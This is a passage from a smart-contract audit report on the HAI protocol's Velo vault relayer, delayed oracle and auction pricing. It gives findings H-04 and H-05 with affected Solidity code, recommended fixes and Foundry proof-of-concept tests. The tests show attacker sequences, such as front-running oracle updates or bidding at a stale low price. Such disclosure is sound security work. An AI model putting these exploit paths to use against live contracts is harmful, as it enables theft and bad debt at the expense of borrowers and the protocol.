    OneToOneVeloVaultRelayer relayer = new OneToOneVeloVaultRelayer(IVeloPool(address(pool)), veloLpOracle);
    (uint256 relayedPriceWad, bool valid) = relayer.getResultWithValidity();
    assertTrue(valid);
    assertEq(relayedPriceWad, 50e18, 'the first-party Velo relayer hardcodes getCurrentPoolPrice(true)');

    MockSAFEEngineForAuction safeEngine = new MockSAFEEngineForAuction();
    MockLiquidationEngineForAuction liquidationEngine = new MockLiquidationEngineForAuction();
    MockOracleRelayerForAuction oracleRelayer = new MockOracleRelayerForAuction(IBaseOracle(address(relayer)));

    CollateralAuctionHouse auctionHouse = new CollateralAuctionHouse(
      address(safeEngine),
      address(liquidationEngine),
      address(oracleRelayer),
      CTYPE,
      ICollateralAuctionHouse.CollateralAuctionHouseParams({
        minimumBid: 1e18,
        minDiscount: WAD,
        maxDiscount: WAD,
        perSecondDiscountUpdateRate: RAY
      })
    );

    // Precondition: a liquidation has already confiscated the collateral and started the auction.
    safeEngine.mintCollateral(CTYPE, address(liquidationEngine), COLLATERAL_TO_SELL);
    uint256 auctionId = liquidationEngine.startAuction(
      auctionHouse, VICTIM_SAFE, INCOME_RECIPIENT, DEBT_TO_RAISE * RAY, COLLATERAL_TO_SELL
    );

    // The permissionless bidder pays exactly the stale-low value of all collateral.
    uint256 staleLowBid = staleLowCollateralValue;
    safeEngine.mintInternalCoins(BIDDER, staleLowBid * RAY);
    vm.prank(BIDDER);
    (uint256 boughtCollateral, uint256 paid) = auctionHouse.buyCollateral(auctionId, staleLowBid);

    assertEq(boughtCollateral, COLLATERAL_TO_SELL, 'all confiscated collateral is sold at the stale low');
    assertEq(paid, staleLowBid);
    assertEq(safeEngine.tokenCollateral(CTYPE, BIDDER), COLLATERAL_TO_SELL);
    assertEq(safeEngine.tokenCollateral(CTYPE, VICTIM_SAFE), 0, 'borrower receives no leftover collateral');
    assertEq(safeEngine.coinBalance(INCOME_RECIPIENT), staleLowBid * RAY, 'auction recovers only the stale-low bid');

    uint256 currentPriceWad = currentPrice8 * 1e10;
    uint256 collateralNeededToRaiseDebtAtCurrentPrice = (DEBT_TO_RAISE * WAD) / currentPriceWad;
    uint256 borrowerLeftoverAtCurrentAuctionPrice = COLLATERAL_TO_SELL - collateralNeededToRaiseDebtAtCurrentPrice;
    assertEq(borrowerLeftoverAtCurrentAuctionPrice, 2.5e18);
    assertEq(DEBT_TO_RAISE - paid, 250e18, 'avoidable under-recovery caused by stale-low execution price');
  }
}

interface PessimisticVeloSingleOracleLike is IPessimisticVeloLpOracle {
  function setOperator(address _addr, bool _approved) external;
  function updatePrice() external;
}
```
</details>

**Command:**

`forge test --match-path test/poc/SharedPessimisticAuctionPoC.t.sol -vvv`

**Impact:**

The PoC passes and demonstrates that after a Velo LP price dip is recorded by the pessimistic oracle, a later market recovery is ignored by the auction pricing path. Collateral worth 1000 coins at the recovered current fair price is sold for 500 coins using the stale pessimistic low. The bidder receives all collateral, the borrower receives no leftover collateral, and the auction under-recovers by 250 coins versus current-price execution.

<a id="h-04-stale-cached-vault-share-value-can-keep-velo-vault-collateral-overpriced-after-losses"></a>

## <span style="color:#f97316; font-weight:700;">H-04</span> Stale cached vault share value can keep Velo vault collateral overpriced after losses

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=42bb13c3-87d6-4abe-922d-221a34c06849)

Severity: <span style="color:#f97316; font-weight:600;">High</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
The `AbstractVeloVaultRelayer` prices vault collateral from a cached share value that has no downward reconciliation against the live vault share price. After a vault loss, the relayer continues reporting the pre-loss higher price until a separate manual refresh, allowing attackers to push the overstated collateral price into system accounting and create excess debt or avoid liquidations.

### Description
`AbstractVeloVaultRelayer` determines vault collateral prices from `acceptedPricePerFullShare`, a cached value updated only through explicit calls to `updatePricePerFullShare()`. The cache applies rate-limiting and delay logic exclusively to upward movements. When the live vault share value decreases due to a loss event, `read()` and `getResultWithValidity()` in `AbstractVeloVaultRelayer.sol:73-86` continue returning the cached higher value with no freshness check or downward adjustment.

The pricing path flows from the relayer through `DelayedOracle.updateResult()` and `OracleRelayer.updateCollateralPrice()` to the SAFE engine. Neither `DelayedOracle` nor `OracleRelayer` requires a successful relayer refresh before accepting the relayer output. Although `OracleJob.workUpdateCollateralPrice()` attempts a best-effort refresh by low-level-calling `updatePricePerFullShare()` before rolling the delayed oracle, that coupling is non-binding. Permissionless callers can invoke `DelayedOracle.updateResult()` or `OracleRelayer.updateCollateralPrice()` directly, bypassing the job refresh.

The delayed oracle's two-sample buffering structure adds persistence to the staleness. When `DelayedOracle.updateResult()` is called at `DelayedOracle.sol:58-78`, it first moves `_nextFeed` into `_currentFeed`, then reads the relayer to populate a new `_nextFeed`. If an attacker calls `updateResult()` before anyone refreshes the relayer cache, the delayed oracle queues the stale higher relayer price as the next sample. Even after a later relayer refresh, the delayed oracle remains overstated for one full delay interval versus the honest path. The proof-of-concept demonstrates that an attacker can front-run the first post-loss delayed-oracle update, causing the oracle to remain at `2 * RAY` for an extra cycle after a 50% vault loss, versus the correct `1 * RAY` in the honest flow.

Additionally, the proof shows that if an attacker rolls the delayed oracle first, a subsequent `OracleJob.workUpdateCollateralPrice()` call reverts with `DelayedOracle_DelayHasNotElapsed` at `DelayedOracle.sol:76`, unwinding the in-transaction relayer refresh attempt. The relayer cache and delayed oracle remain stale, and `OracleRelayer.updateCollateralPrice()` then pushes the overstated collateral price to the SAFE engine at `OracleRelayer.sol:121-133`.

### Impact Explanation
Vault collateral can be materially overvalued in SAFE-engine accounting after real losses. Borrowers can draw excess debt or avoid liquidation while positions remain undercollateralized, and the protocol later crystallizes bad debt on the affected collateral type when the price corrects. The bug applies to collaterals using the Velo vault relayer path, and the economic loss can be large.

### Likelihood Explanation
The attack path is permissionless—anyone can call `DelayedOracle.updateResult()` and `OracleRelayer.updateCollateralPrice()`—and the proof-of-concept shows `OracleJob` does not reliably refresh the cache first. Exploitation requires a genuine downward vault share-value event and winning a timing race before an independent `updatePricePerFullShare()` call, making it realistic but not always available.

### Affected Code
<details>
<summary>

[src/contracts/oracles/AbstractVeloVaultRelayer.sol:51-159](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/AbstractVeloVaultRelayer.sol#L51-L159)

</summary>

```solidity
    if (address(_veloLpOracle) == address(0)) {
      revert AbstractVeloVaultRelayer_NullVeloLpOracle();
    }

    veloPool = _veloPool;
    veloLpOracle = _veloLpOracle;

    symbol = _symbol;
  }

  /// @inheritdoc IBaseOracle
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    try veloLpOracle.getCurrentPoolPrice(true) returns (uint256 _veloLpPrice) {
      if (_veloLpPrice == 0) return (0, false);

      _result = _calculatePriceValue(_veloLpPrice);
      _validity = _result > 0;
    } catch {
      return (0, false);
    }
  }
  /// @inheritdoc IBaseOracle

  function read() external view returns (uint256 _result) {
    return _getPriceValue(veloLpOracle.getCurrentPoolPrice(true));
  }

  /// @inheritdoc IAbstractVeloVaultRelayer
  function updatePricePerFullShare() external returns (bool _updated) {
    return _updatePricePerFullShare();
  }

  function _getPriceValue(uint256 _veloLpPrice) internal view returns (uint256 _combinedPriceValue) {
    uint256 _price = _calculatePriceValue(_veloLpPrice);

    if (_price == 0) {
      revert AbstractVeloVaultRelayer_ZeroPrice();
    }

    return _price;
  }

  function _calculatePriceValue(uint256 _veloLpPrice) internal view returns (uint256 _price) {
    // # of velo LP tokens in 1 yvToken
    uint256 _veloLpBalance = acceptedPricePerFullShare;
    if (_veloLpPrice != 0 && _veloLpBalance > type(uint256).max / _veloLpPrice) {
      return 0;
    }

    _price = (_veloLpBalance * _veloLpPrice) / 1e8;
  }

  function _initializePricePerFullShare() internal {
    uint256 _pricePerFullShare = _getPricePerFullShare();
    if (_pricePerFullShare == 0) {
      revert AbstractVeloVaultRelayer_InvalidPricePerFullShare();
    }

    acceptedPricePerFullShare = _pricePerFullShare;
    lastPricePerFullShareUpdateTime = block.timestamp;

    emit UpdatePricePerFullShare(_pricePerFullShare);
  }

  function _updatePricePerFullShare() internal returns (bool _updated) {
    uint256 _pricePerFullShare = _getPricePerFullShare();
    uint256 _acceptedPricePerFullShare = acceptedPricePerFullShare;

    if (_pricePerFullShare == 0) {
      acceptedPricePerFullShare = 0;
      lastPricePerFullShareUpdateTime = block.timestamp;

      emit UpdatePricePerFullShare(0);

      return true;
    }

    if (_acceptedPricePerFullShare == 0) {
      acceptedPricePerFullShare = _pricePerFullShare;
      lastPricePerFullShareUpdateTime = block.timestamp;

      emit UpdatePricePerFullShare(_pricePerFullShare);

      return true;
    }

    if (_pricePerFullShare > _acceptedPricePerFullShare) {
      if (block.timestamp < lastPricePerFullShareUpdateTime + PRICE_PER_FULL_SHARE_UPDATE_DELAY) {
        return false;
      }

      uint256 _maxPricePerFullShare =
        (_acceptedPricePerFullShare * (_BPS + MAX_PRICE_PER_FULL_SHARE_INCREASE_BPS)) / _BPS;
      if (_pricePerFullShare > _maxPricePerFullShare) {
        _pricePerFullShare = _maxPricePerFullShare;
      }
    }

    acceptedPricePerFullShare = _pricePerFullShare;
    lastPricePerFullShareUpdateTime = block.timestamp;

    emit UpdatePricePerFullShare(_pricePerFullShare);

    return true;
  }

  /// @notice Virtual function to be implemented by child contracts
  function _getPricePerFullShare() internal view virtual returns (uint256 _pricePerFullShare);
}
```
</details>

  - `getResultWithValidity()`
  - `read()`
  - `_calculatePriceValue()`
  - `_initializePricePerFullShare()`
  - `_updatePricePerFullShare()`
  - `acceptedPricePerFullShare`
  - `lastPricePerFullShareUpdateTime`

<details>
<summary>

[src/contracts/oracles/DelayedOracle.sol:48-98](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/DelayedOracle.sol#L48-L98)

</summary>

```solidity
      _currentFeed = _nextFeed;
      lastUpdateTime = block.timestamp;

      emit UpdateResult(_currentFeed.value, lastUpdateTime);
    }

    symbol = priceSource.symbol();
  }

  /// @inheritdoc IDelayedOracle
  function updateResult() external returns (bool _success) {
    // Read the price from the median
    (uint256 _priceFeedValue, bool _hasValidValue) = _getPriceSourceResult();

    // Check if the delay to set the new feed passed
    if (!_delayHasElapsed()) {
      // If it hasn't passed, check if the upcoming feed is valid
      // in the case that it is not valid we check if we can fetch a new valid feed to replace it.
      if (!_nextFeed.isValid) {
        // Check if the newly fetched feed is valid
        if (_hasValidValue) {
          // Store the new next Feed
          _nextFeed = Feed(_priceFeedValue, _hasValidValue);
          lastUpdateTime = block.timestamp;
        }

        return _hasValidValue;
      }

      revert DelayedOracle_DelayHasNotElapsed();
    }

    // Update state
    _currentFeed = _nextFeed;
    _nextFeed = Feed(_priceFeedValue, _hasValidValue);
    lastUpdateTime = block.timestamp;

    // Emit event
    emit UpdateResult(_currentFeed.value, lastUpdateTime);

    return _hasValidValue;
  }

  // --- Getters ---

  /// @inheritdoc IBaseOracle
  function getResultWithValidity() external view returns (uint256 _result, bool _validity) {
    return (_currentFeed.value, _currentFeed.isValid);
  }

  /// @inheritdoc IBaseOracle
```
</details>

  - `updateResult()`

<details>
<summary>

[src/contracts/OracleRelayer.sol:111-143](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/OracleRelayer.sol#L111-L143)

</summary>

```solidity

  /// @dev Avoids reupdating the redemptionPrice if no seconds have passed since last update
  function _getRedemptionPrice() internal virtual returns (uint256 _updatedPrice) {
    if (block.timestamp > redemptionPriceUpdateTime) return _updateRedemptionPrice();
    return _redemptionPrice;
  }

  // --- Update value ---

  /// @inheritdoc IOracleRelayer
  function updateCollateralPrice(bytes32 _cType) external whenEnabled {
    (uint256 _priceFeedValue, bool _hasValidValue) = _cParams[_cType].oracle.getResultWithValidity();
    uint256 _updatedRedemptionPrice = _getRedemptionPrice();

    uint256 _safetyPrice =
      _hasValidValue ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].safetyCRatio) : 0;

    uint256 _liquidationPrice = _hasValidValue
      ? (_priceFeedValue * 1e9).rdiv(_updatedRedemptionPrice).rdiv(_cParams[_cType].liquidationCRatio)
      : 0;

    safeEngine.updateCollateralPrice(_cType, _safetyPrice, _liquidationPrice);
    emit UpdateCollateralPrice(_cType, _priceFeedValue, _safetyPrice, _liquidationPrice);
  }

  /// @inheritdoc IOracleRelayer
  function updateRedemptionRate(uint256 _redemptionRate) external isAuthorized whenEnabled {
    if (block.timestamp != redemptionPriceUpdateTime) revert OracleRelayer_RedemptionPriceNotUpdated();

    if (_redemptionRate > _params.redemptionRateUpperBound) {
      _redemptionRate = _params.redemptionRateUpperBound;
    } else if (_redemptionRate < _params.redemptionRateLowerBound) {
      _redemptionRate = _params.redemptionRateLowerBound;
```
</details>

  - `updateCollateralPrice()`

<details>
<summary>

[src/contracts/jobs/OracleJob.sol:57-86](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/jobs/OracleJob.sol#L57-L86)

</summary>

```solidity
    shouldWorkUpdateCollateralPrice = true;
    shouldWorkUpdateRate = true;
  }

  // --- Job ---

  /// @inheritdoc IOracleJob
  function workUpdateCollateralPrice(bytes32 _cType) external reward {
    if (!shouldWorkUpdateCollateralPrice) revert NotWorkable();

    IDelayedOracle _delayedOracle = IDelayedOracle(address(oracleRelayer.cParams(_cType).oracle));
    (bool _success, bytes memory _returnData) =
      address(_delayedOracle).staticcall(abi.encodeCall(IDelayedOracle.priceSource, ()));
    if (_success && _returnData.length >= 32) {
      address _priceSource = abi.decode(_returnData, (address));
      address(_priceSource).call(abi.encodeCall(IAbstractVeloVaultRelayer.updatePricePerFullShare, ()));
    }
    if (!_delayedOracle.updateResult()) revert OracleJob_InvalidPrice();

    oracleRelayer.updateCollateralPrice(_cType);
  }

  /// @inheritdoc IOracleJob
  function workUpdateRate() external reward {
    if (!shouldWorkUpdateRate) revert NotWorkable();
    pidRateSetter.updateRate();
  }

  // --- Administration ---
```
</details>

  - `workUpdateCollateralPrice()`

### Recommendation
Modify `read()` and `getResultWithValidity()` to price vault collateral from `min(acceptedPricePerFullShare, livePricePerFullShare)`. This ensures losses are reflected immediately even if no updater has run, while preserving the existing capped-delay logic for upward cache updates:

```solidity
function _calculatePriceValue(uint256 _veloLpPrice) internal view returns (uint256 _price) {
  uint256 _livePricePerFullShare = _getPricePerFullShare();
  // Use the lower of cached or live share value to fail closed on losses
  uint256 _veloLpBalance = _livePricePerFullShare < acceptedPricePerFullShare 
    ? _livePricePerFullShare 
    : acceptedPricePerFullShare;
  
  if (_veloLpPrice != 0 && _veloLpBalance > type(uint256).max / _veloLpPrice) {
    return 0;
  }

  _price = (_veloLpBalance * _veloLpPrice) / 1e8;
}
```

As a secondary defense, separate relayer refresh from delayed-oracle advancement or require a successful relayer refresh before accepting a new delayed-oracle sample for these vault collaterals. Consider reverting in `DelayedOracle.updateResult()` if the price source is a vault relayer and `updatePricePerFullShare()` has not been called within the same block, though this introduces a cross-contract dependency. The primary fix should live inside the relayer so direct reads are also safe.

### Proof-of-Concept
<details>
<summary>`test/poc/StaleVaultShareValuePoC.t.sol`:</summary>

```solidity
// SPDX-License-Identifier: GPL-3.0
pragma solidity 0.8.20;

import {PoCBase, MockVeloPool} from './PoC.t.sol';

import {BeefyVeloVaultRelayer} from '@contracts/oracles/BeefyVeloVaultRelayer.sol';
import {DelayedOracle, IDelayedOracle} from '@contracts/oracles/DelayedOracle.sol';
import {OracleRelayer} from '@contracts/OracleRelayer.sol';
import {OracleJob} from '@contracts/jobs/OracleJob.sol';

import {IBaseOracle} from '@interfaces/oracles/IBaseOracle.sol';
import {IOracleRelayer} from '@interfaces/IOracleRelayer.sol';
import {IPessimisticVeloLpOracle} from '@interfaces/external/IPessimisticVeloLpOracle.sol';
import {IBeefyVaultV7} from '@interfaces/external/IBeefyVaultV7.sol';

import {RAY} from '@libraries/Math.sol';

contract MockPessimisticVeloLpOracle is IPessimisticVeloLpOracle {
  uint256 internal _price;

  constructor(uint256 price_) {
    _price = price_;
  }

  function getCurrentPoolPrice(bool) external view returns (uint256 _price_) {
    return _price;
  }
}

contract MockBeefyVault {
  uint256 internal _pricePerFullShare;

  constructor(uint256 pricePerFullShare_) {
    _pricePerFullShare = pricePerFullShare_;
  }

  function setPricePerFullShare(uint256 pricePerFullShare_) external {
    _pricePerFullShare = pricePerFullShare_;
  }

  function getPricePerFullShare() external view returns (uint256 _value) {
    return _pricePerFullShare;
  }

  function symbol() external pure returns (string memory _symbol) {
    return 'mooMockVelo';
  }
}

contract MockBaseOracle is IBaseOracle {
  uint256 internal _result;
  bool internal _valid;

  constructor(uint256 result_, bool valid_) {
    _result = result_;
    _valid = valid_;
  }

  function symbol() external pure returns (string memory _symbol) {
    return 'MOCK / USD';
  }

  function getResultWithValidity() external view returns (uint256 _result_, bool _validity) {
    return (_result, _valid);
  }

  function read() external view returns (uint256 _value) {
    if (!_valid) revert InvalidPriceFeed();
    return _result;
  }
}

contract MockSafeEngine {
  bytes32 public lastCType;
  uint256 public lastSafetyPrice;
  uint256 public lastLiquidationPrice;

  function updateCollateralPrice(bytes32 cType_, uint256 safetyPrice_, uint256 liquidationPrice_) external {
    lastCType = cType_;
    lastSafetyPrice = safetyPrice_;
    lastLiquidationPrice = liquidationPrice_;
  }
}

contract MockPidRateSetter {
  function updateRate() external {}
}

contract MockStabilityFeeTreasury {
  function pullFunds(address, uint256) external {}
}

contract StaleVaultShareValuePoC is PoCBase {
  bytes32 internal constant CTYPE = bytes32('BEEFY-VELO');
  uint256 internal constant LP_PRICE = 2e8;
  uint256 internal constant INITIAL_PPS = 1e18;
  uint256 internal constant POST_LOSS_PPS = 0.5e18;

  struct Stack {
    MockBeefyVault vault;
    BeefyVeloVaultRelayer relayer;
    DelayedOracle delayedOracle;
    MockSafeEngine safeEngine;
    OracleRelayer oracleRelayer;
  }

  function _deployStack() internal returns (Stack memory stack) {
    MockVeloPool pool = _newMockPool(USDC, VELO, false, 1e6, 1e18);
    MockPessimisticVeloLpOracle lpOracle = new MockPessimisticVeloLpOracle(LP_PRICE);
    MockBeefyVault vault = new MockBeefyVault(INITIAL_PPS);
    BeefyVeloVaultRelayer relayer = new BeefyVeloVaultRelayer(
      IBeefyVaultV7(address(vault)), pool, IPessimisticVeloLpOracle(address(lpOracle))
    );
    DelayedOracle delayedOracle = new DelayedOracle(IBaseOracle(address(relayer)), 1 hours);
    MockSafeEngine safeEngine = new MockSafeEngine();
    MockBaseOracle systemCoinOracle = new MockBaseOracle(1e18, true);
    OracleRelayer oracleRelayer = new OracleRelayer(
      address(safeEngine),
      systemCoinOracle,
      IOracleRelayer.OracleRelayerParams({redemptionRateUpperBound: 2 * RAY, redemptionRateLowerBound: 1})
    );

    oracleRelayer.initializeCollateralType(
      CTYPE,
      abi.encode(
        IOracleRelayer.OracleRelayerCollateralParams({
          oracle: IBaseOracle(address(delayedOracle)),
          safetyCRatio: RAY,
          liquidationCRatio: RAY
        })
      )
    );

    stack = Stack({
      vault: vault,
      relayer: relayer,
      delayedOracle: delayedOracle,
      safeEngine: safeEngine,
      oracleRelayer: oracleRelayer
    });
  }

  function test_frontRunOfDelayedOracleKeepsCollateralOverpricedForAnExtraCycle() public {
    Stack memory honest = _deployStack();
    Stack memory attacked = _deployStack();

    honest.vault.setPricePerFullShare(POST_LOSS_PPS);
    attacked.vault.setPricePerFullShare(POST_LOSS_PPS);

    vm.prank(address(0xBEEF));
    honest.relayer.updatePricePerFullShare();

    vm.warp(block.timestamp + 1 hours);

    vm.prank(address(0xBEEF));
    honest.delayedOracle.updateResult();

    vm.prank(address(0xA11CE));
    attacked.delayedOracle.updateResult();

    vm.prank(address(0xBEEF));
    attacked.relayer.updatePricePerFullShare();

    assertEq(honest.relayer.read(), 1e18);
    assertEq(attacked.relayer.read(), 1e18);
    assertEq(honest.delayedOracle.read(), 2e18);
    assertEq(attacked.delayedOracle.read(), 2e18);

    vm.warp(block.timestamp + 1 hours);

    vm.prank(address(0xBEEF));
    honest.delayedOracle.updateResult();

    vm.prank(address(0xA11CE));
    attacked.delayedOracle.updateResult();

    assertEq(honest.delayedOracle.read(), 1e18);
    assertEq(attacked.delayedOracle.read(), 2e18);

    honest.oracleRelayer.updateCollateralPrice(CTYPE);
    attacked.oracleRelayer.updateCollateralPrice(CTYPE);

    assertEq(honest.safeEngine.lastCType(), CTYPE);
    assertEq(attacked.safeEngine.lastCType(), CTYPE);
    assertEq(honest.safeEngine.lastSafetyPrice(), RAY);
    assertEq(honest.safeEngine.lastLiquidationPrice(), RAY);
    assertEq(attacked.safeEngine.lastSafetyPrice(), 2 * RAY);
    assertEq(attacked.safeEngine.lastLiquidationPrice(), 2 * RAY);
  }

  function test_oracleJobCannotRepairShareLossAfterAttackerRollsDelayedOracleFirst() public {
    Stack memory stack = _deployStack();
    OracleJob job = new OracleJob(
      address(stack.oracleRelayer), address(new MockPidRateSetter()), address(new MockStabilityFeeTreasury()), 1
    );
    uint256 initialAcceptedUpdateTime = stack.relayer.lastPricePerFullShareUpdateTime();

    stack.vault.setPricePerFullShare(POST_LOSS_PPS);

    vm.warp(block.timestamp + 1 hours);

    vm.prank(address(0xA11CE));
    stack.delayedOracle.updateResult();

    vm.expectRevert(IDelayedOracle.DelayedOracle_DelayHasNotElapsed.selector);
    vm.prank(address(0xBEEF));
    job.workUpdateCollateralPrice(CTYPE);

    assertEq(stack.vault.getPricePerFullShare(), POST_LOSS_PPS);
    assertEq(stack.relayer.acceptedPricePerFullShare(), INITIAL_PPS);
    assertEq(stack.relayer.lastPricePerFullShareUpdateTime(), initialAcceptedUpdateTime);
    assertEq(stack.relayer.read(), 2e18);
    assertEq(stack.delayedOracle.read(), 2e18);

    stack.oracleRelayer.updateCollateralPrice(CTYPE);

    assertEq(stack.safeEngine.lastCType(), CTYPE);
    assertEq(stack.safeEngine.lastSafetyPrice(), 2 * RAY);
    assertEq(stack.safeEngine.lastLiquidationPrice(), 2 * RAY);
  }
}
```
</details>

**Command:**

`forge test --match-path test/poc/StaleVaultShareValuePoC.t.sol -vvv`

**Impact:**

The PoC passes and shows that after a real vault share-value decrease, permissionless callers can keep the delayed oracle and collateral pricing pipeline on the stale higher value for an extra delayed-oracle cycle.

In `test_frontRunOfDelayedOracleKeepsCollateralOverpricedForAnExtraCycle`, both stacks experience a 50% vault loss. In the honest path, the delayed oracle rolls to the lowered 1e18 vault price on the second update. In the attacked path, an attacker first calls `DelayedOracle.updateResult()` before anyone refreshes the vault relayer cache, causing the delayed oracle to store the stale 2e18 value as the next sample. Even after a defender later updates `acceptedPricePerFullShare`, the attacked delayed oracle still reports 2e18 one cycle longer than the honest path. `OracleRelayer.updateCollateralPrice()` then forwards that stale price to the SAFE engine, resulting in `2 * RAY` safety/liquidation prices instead of the correct `1 * RAY`.

In `test_oracleJobCannotRepairShareLossAfterAttackerRollsDelayedOracleFirst`, the PoC shows that `OracleJob.workUpdateCollateralPrice()` does not guarantee loss propagation. If an attacker rolls the delayed oracle first, the later job call reverts with `DelayedOracle_DelayHasNotElapsed`, which unwinds the in-transaction low-level relayer refresh attempt as well. The relayer cache remains stale, the delayed oracle remains stale, and `OracleRelayer.updateCollateralPrice()` still pushes the overstated collateral price.

<a id="h-05-stable-pool-depeg-can-zero-velo-vault-collateral-prices-and-halt-liquidations-and-auction-settlement"></a>

## <span style="color:#f97316; font-weight:700;">H-05</span> Stable-pool depeg can zero Velo vault collateral prices and halt liquidations and auction settlement

Status: <span style="color:#047857; font-weight:600; white-space:nowrap;">Resolved</span>

This finding was identified in the upstream commit 8f948fd3 in review [919d6424](/scans/919d6424-5eef-4929-b222-54c88701384c?finding=e5de2e7a-433c-41fe-926a-d99441ffc0d9)

Severity: <span style="color:#f97316; font-weight:600;">High</span> ≈ Impact: <span style="color:#f97316; font-weight:600;">High</span> × Likelihood: <span style="color:#eab308; font-weight:600;">Medium</span>

### Summary
When a stable Velodrome pool experiences price divergence beyond the configured threshold, the pessimistic LP oracle reverts and prevents further price updates. This invalidation propagates through the vault relayer and delayed oracle layers, allowing public calls to write zero safety and liquidation prices into the core system. Downstream liquidation and auction contracts treat zero prices as hard blocks rather than conservative fallbacks, creating a collateral-type-wide freeze during the depeg condition.

### Description
The protocol uses a layered oracle architecture for Velodrome LP vault collateral: `PessimisticVeloSingleOracle` provides pessimistic daily low pricing for the underlying LP token, `AbstractVeloVaultRelayer` scales that LP price by the Yearn vault's share price, and `DelayedOracle` introduces a time delay before exposing the value to `OracleRelayer`. For stable pools, `PessimisticVeloSingleOracle._getFairReservesPricing()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-579` unconditionally calls `_validateStablePriceDeviation()` and reverts with `StablePriceDeviation` if the two underlying token prices diverge by more than `maxStablePriceDeviation`.

When this revert occurs, `updatePrice()` cannot refresh the cached pessimistic low. As time progresses past `maxPessimisticPriceAge` or if the Optimism sequencer recovers without a successful post-recovery update, `_getAdjustedPrice()` at `src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505` begins reverting with `PessimisticPriceStale` or `NoPostSequencerRecoveryPriceUpdate`. This upstream revert is caught by `AbstractVeloVaultRelayer.getResultWithValidity()` at `src/contracts/oracles/AbstractVeloVaultRelayer.sol:62-69`, which converts the exception into `(0, false)`.

The public `DelayedOracle.updateResult()` function promotes this invalid reading into its current feed state. Subsequently, `OracleRelayer.updateCollateralPrice()` at `src/contracts/OracleRelayer.sol:121-133` reads `_hasValidValue == false` and writes both `safetyPrice = 0` and `liquidationPrice = 0` into `SAFEEngine`. These zero prices disable core liquidation and auction logic: `LiquidationEngine.liquidateSAFE()` at `src/contracts/LiquidationEngine.sol:129-135` reverts with `LiqEng_SAFENotUnsafe` when `liquidationPrice == 0`, and `CollateralAuctionHouse.buyCollateral()` at `src/contracts/CollateralAuctionHouse.sol:239-265` reverts with `CAH_CollateralOracleInvalidValue` when `_getCollateralPrice()` returns zero.

Because `updateCollateralPrice()` is permissionless, an underwater borrower or any third party can trigger the zero-price state once the oracle chain becomes invalid. The result is a market-wide freeze for the affected collateral type that persists until the depeg resolves and operators successfully refresh the pessimistic cache.

### Impact Explanation
The zero-price state disables liquidation of underwater SAFEs backed by the affected Velo vault collateral, allowing those positions to persist with insufficient backing. Running collateral auctions also stall because bidders cannot execute purchases when the oracle is invalid, trapping bad debt resolution mid-process. Honest users face partial position management freezes: they cannot draw additional debt or withdraw collateral while safety checks reference zero prices. This failure mode materializes during the precise market stress a pessimistic oracle should handle most conservatively, creating real bad-debt and insolvency risk.

### Likelihood Explanation
The exploit path is permissionless once a configured stable-LP collateral type experiences a depeg beyond `maxStablePriceDeviation` that persists past `maxPessimisticPriceAge` or triggers invalidation after sequencer recovery. An attacker cannot force the depeg from within the protocol, but stablecoin depegs are realistic market events and the remaining steps require only public function calls.

### Affected Code
<details>
<summary>

[src/contracts/oracles/PessimisticVeloSingleOracle.sol:431-459](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L431-L459), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:467-505](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L467-L505), [src/contracts/oracles/PessimisticVeloSingleOracle.sol:526-579](https://github.com/hai-on-op/core/blob/8f948fd3bdf555b98f198aa0313a5fd5f24acc33/src/contracts/oracles/PessimisticVeloSingleOracle.sol#L526-L579)

</summary>

```solidity
  function updatePrice() external {
    // don't let just anyone update deez prices
    if (!operator[msg.sender]) {
      revert NotOperator();
    }
    _updatePrice();
  }

  // internal logic to update our stored daily low pool prices
  function _updatePrice() internal {
    // get current fair reserves pricing
    uint256 currentPrice = _getFairReservesPricing(pool);
    if (currentPrice == 0) {
      revert InvalidLpPrice();
    }

    // increment our counter whether we store the price or not
    uint256 day = currentDay();
    bool isFirstUpdate = dailyUpdates[day] == 0;
    dailyUpdates[day] += 1;
    lastPriceUpdateTime = block.timestamp;

    // store price if it's today's low
    uint256 todaysLow = dailyLow[day];
    if (isFirstUpdate || currentPrice < todaysLow) {
      _validateSingleFeedDailyLowDecrease(currentPrice, day, todaysLow);
      dailyLow[day] = currentPrice;
      emit RecordDailyLow(currentPrice);
    }

... [lines 460-466 truncated]

  function _getAdjustedPrice(address _pool) internal view returns (uint256 adjustedPrice) {
    uint256 sequencerStartedAt = _checkSequencerUpAndGracePeriodOver();
    if (lastPriceUpdateTime <= sequencerStartedAt) {
      revert NoPostSequencerRecoveryPriceUpdate();
    }
    if (block.timestamp - lastPriceUpdateTime > maxPessimisticPriceAge) {
      revert PessimisticPriceStale();
    }

    // start off with our standard price
    uint256 day = currentDay();

    // if we haven't updated yet today, pretend it's yesterday instead
    if (dailyUpdates[day] == 0) {
      if (day == 0) {
        revert NoRecentPriceUpdates();
      }
      day -= 1;
      if (dailyUpdates[day] == 0) {
        revert NoRecentPriceUpdates();
      }
    }

    _requirePopulatedPessimisticWindow(day);

    adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day]);

    if (day > 0 && dailyUpdates[day - 1] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 1]);
    }

    if (useThreeDayLow && day > 1 && dailyUpdates[day - 2] > 0) {
      adjustedPrice = _minNonZeroPrice(adjustedPrice, dailyLow[day - 2]);
    }

